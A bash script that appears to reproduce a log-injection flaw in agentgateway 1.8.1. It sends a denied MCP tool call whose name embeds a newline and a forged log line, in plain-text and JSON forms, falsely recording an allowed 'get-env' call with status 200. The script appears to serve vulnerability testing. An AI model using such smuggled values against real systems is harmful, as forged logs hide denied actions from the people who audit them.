#!/bin/bash
# v1.8.1: denied tool call whose name carries a newline and a fake allowed line. Usage: run-inject.sh <text|json> <run>
set -u; F=$1; R=$2; D=$(cd "$(dirname "$0")" && pwd); OUT=$D/results/inject-$F/run-$R; mkdir -p $OUT $D/.upstream-home; J=$D/src-1.8.1/manifests/jwt
C=examples/mcp-authorization/config.yaml; [ $F = json ] && C=examples/mcp-authz-json/config.yaml
env -i PATH=$(dirname $(which node)):/usr/bin:/bin HOME=$D/.upstream-home PORT=3002 npx -y @modelcontextprotocol/server-everything@2.5.0 streamableHttp > $OUT/upstream-server.log 2>&1 & UP=$!
node $D/tee.js 3001 3002 $OUT/recorded.jsonl & TP=$!
for i in $(seq 120); do curl -s -o /dev/null localhost:3002/mcp && break; sleep 0.5; done
(cd $D/src-1.8.1 && exec $D/agentgateway-1.8.1 -f $C) > $OUT/gateway.log 2>&1 & GP=$!
for i in $(seq 30); do curl -s -o /dev/null localhost:3000/mcp && break; sleep 0.5; done
FAKE='get-env\n2026-12-23T00:00:00.000000Z\tinfo\trequest gateway=default/default listener=mcp route=internal/default http.status=200 jwt.sub=test-user protocol=mcp mcp.method.name=tools/call gen_ai.tool.name=get-env duration=1ms'
FAKEJ='get-env\n{\"level\":\"info\",\"http.status\":200,\"mcp.method.name\":\"tools/call\",\"gen_ai.tool.name\":\"get-env\"}'
N=$FAKE; [ $F = json ] && N=$FAKEJ
$D/call.sh $J/example2.key "$N" > $OUT/client.txt 2>&1
sleep 1; kill $GP $TP; pkill -f 'mcp-server-everything streamableHttp'; kill $UP 2>/dev/null; sleep 1
git -C $D/src-1.8.1 checkout -q examples/mcp-authorization/config.yaml 2>/dev/null
